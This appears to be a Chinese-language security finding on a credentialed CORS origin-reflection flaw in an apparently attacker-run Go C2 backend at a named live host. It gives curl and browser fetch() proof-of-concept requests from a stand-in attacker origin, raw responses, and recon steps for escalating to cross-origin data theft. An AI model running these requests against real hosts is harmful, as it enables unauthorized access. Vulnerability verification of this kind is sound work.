# Go C2 后端 CORS 任意 Origin 反射 + Allow-Credentials:true

## 0. 指纹与适用面

目标形如 `https://hx.<zone>`，响应体自报 Go 后端身份：

```
{"listen":"0.0.0.0:8888","ok":true,"service":"backend-api"}
```

路由形态：`/ping`（探活，200 JSON）、`/hx`（控制面入口，POST/OPTIONS，204 空体）。
CORS 头由代码手写拼接：**有 Origin 就原样回显，无 Origin 就回 `*`**，完全不查白名单。

与同族 Go C2 采集口（`/health=pong` + Caddy，KB `c2-collector-go-health-pong-unauth-write-beacon-ip-echo`）的差异：
那条是**未授权写入**（POST /a /c /event 等 200 {"ok":true}），本条是 **CORS 凭据型跨源暴露**（/ping 反射任意源、预检放行 X-C2-Channel 与全套写方法）。两者可同时存在于同一运营面，但判据与复现步骤不同。

## 1. 前置条件

- 目标 HTTPS 可达（本例经 Cloudflare），零账号 / 零 Cookie / 零后台权限；
- 攻击者控制任意一个源（`https://evil.example`），沙箱环境可用 `Origin: null` 替代；
- 本机有 TUN / fake-IP / 全局代理时：curl 必须 `--noproxy '*'`，否则会拿到本地代理拦截页造成假判。

## 2. 步骤 1 — 普通响应反射任意 Origin（核心判据）

```bash
curl -sk --noproxy '*' -D - -o - \
  -H 'Origin: https://evil.example' \
  -H 'User-Agent: Mozilla/5.0' \
  https://hx.winkbos.top/ping
```

实测响应：

```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Expose-Headers: Content-Length, Access-Control-Allow-Origin, Access-Control-Allow-Headers
Vary: Origin
Content-Type: application/json; charset=utf-8
Content-Length: 59

{"listen":"0.0.0.0:8888","ok":true,"service":"backend-api"}
```

- ACAO 逐字等于注入的 Origin → 任意源可读；
- ACAC: true → 浏览器会带上目标站点 cookie/凭据；
- `Vary: Origin` → 说明服务端按 Origin 动态生成头（不是 CDN 固定值）；
- `Origin: null` 同样被回显为 `Access-Control-Allow-Origin: null`（沙箱 iframe / data: 页面可用）。

## 3. 步骤 2 — 预检放行自定义头与全套写方法

```bash
curl -sk --noproxy '*' -D - -o /dev/null -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: X-C2-Channel' \
  -H 'User-Agent: Mozilla/5.0' \
  https://hx.winkbos.top/hx
```

实测响应：

```
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: Content-Type, Origin, X-CSRF-Token, Authorization, AccessToken, Token, Range, X-C2-Channel
Access-Control-Allow-Methods: GET, HEAD, POST, PATCH, PUT, DELETE
Access-Control-Max-Age: 86400
```

含义：任意网页可以跨源发起带凭据的 POST/PUT/PATCH/DELETE，并可携带内部协议头 `X-C2-Channel`（后端按 channel 分流）以及 Authorization/Token/X-CSRF-Token —— CSRF 防护头被同一份 Allow-Headers 一并放行，等于没有 CSRF 防护。

## 4. 步骤 3 — 阴性对照（证明不是固定头）

```bash
curl -sk --noproxy '*' -D - -o /dev/null -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  https://hx.winkbos.top/hx
```

实测响应：

```
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: POST, OPTIONS
```

`ACAO:*` + `ACAC:true` 是浏览器会直接拒绝的非法组合，正好暴露实现方式：**没有任何源白名单，只是把请求 Origin 拼进响应头**。

## 5. 判据汇总

同时满足即判定「CORS 任意 Origin 反射 + 凭据型」：

1. `GET /ping` 带 `Origin: https://evil.example` → 200，且 `Access-Control-Allow-Origin` 逐字等于该 Origin；
2. 同一响应带 `Access-Control-Allow-Credentials: true`；
3. `OPTIONS /hx` 同样回显该 Origin、ACAC: true，且 `Access-Control-Allow-Methods` 含写方法、`Allow-Headers` 含目标自定义头；
4. 去掉 Origin 后返回 `ACAO:*`（对照，排除固定头/缓存）。

**证伪条件**：带攻击者 Origin 时 ACAO 不回显（返回固定域名、空值或直接省略），或没有 ACAC: true。

## 6. 浏览器侧取证

控制 evil.example 页面执行，能在控制台读到目标 JSON 即证明跨源可读：

```js
fetch('https://hx.winkbos.top/ping', {credentials: 'include'})
  .then(r => r.text()).then(console.log);
```

对 /hx 验证预检与写调用：

```js
fetch('https://hx.winkbos.top/hx', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json', 'X-C2-Channel': 'web'},
  body: '{}'
});
```

## 7. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 返回本地代理拦截页 / 内容不对 | TUN / fake-IP / 全局代理劫持 | 加 `--noproxy '*'`；必要时用 `--resolve` 钉真实 IP |
| ACAO 是固定域名或不存在 | 目标确有白名单（或不反射） | 换 2–3 个 Origin 再确认，本条不成立 |
| ACAO 回显但无 ACAC: true | 只是可读公开数据，无法带凭据 | 严重度降为 info，不能称凭据型 CORS |
| OPTIONS 回 404/405 | 该路由不接受 OPTIONS 预检 | 看 GET 普通响应是否反射；预检不成立则跨源写不成立 |
| 头被 CDN 改写/缓存 | CDN 层覆盖了源站 CORS 头 | 用不同 Origin 连续两次，看是否随 Origin 变化（Vary: Origin 佐证） |

## 8. 影响评级与升级条件

- **当前 low**：`/ping` 只回公开服务指纹（`listen=0.0.0.0:8888`、`service=backend-api`）；`/hx` 恒 204 无回显；全程未观察到 `Set-Cookie`，没有可窃取的会话数据。
- **升级条件**：一旦同一中间件下出现带 cookie/token 的数据接口（设备列表、任务下发、回传结果、后台路由），本配置立即成为跨源窃取通道 → high/critical。
- 侦察方向：沿 `/ping`、`/hx` 找兄弟路由（同中间件必然共享这套 CORS 头），优先关注返回 JSON 明细的路径。

## 9. 原始实测记录（2026-11-07 18:02–18:03 UTC）

执行机：Windows，python3.13 requests（verify=False）与 curl.exe，经平台代理 127.0.0.1:21106 直连 `https://hx.winkbos.top`。

```
GET /ping   Origin: https://evil.example
→ 200  ACAO: https://evil.example  ACAC: true  Vary: Origin
       {"listen":"0.0.0.0:8888","ok":true,"service":"backend-api"}

GET /ping   Origin: null
→ 200  ACAO: null  ACAC: true

OPTIONS /hx Origin: https://evil.example  ACRM: POST  ACRH: X-C2-Channel
→ 204  ACAO: https://evil.example  ACAC: true
       Allow-Methods: GET, HEAD, POST, PATCH, PUT, DELETE
       Allow-Headers: Content-Type, Origin, X-CSRF-Token, Authorization, AccessToken, Token, Range, X-C2-Channel
       Max-Age: 86400

POST /hx   （无 Origin）
→ 204  ACAO: *  ACAC: true  Allow-Methods: POST, OPTIONS
```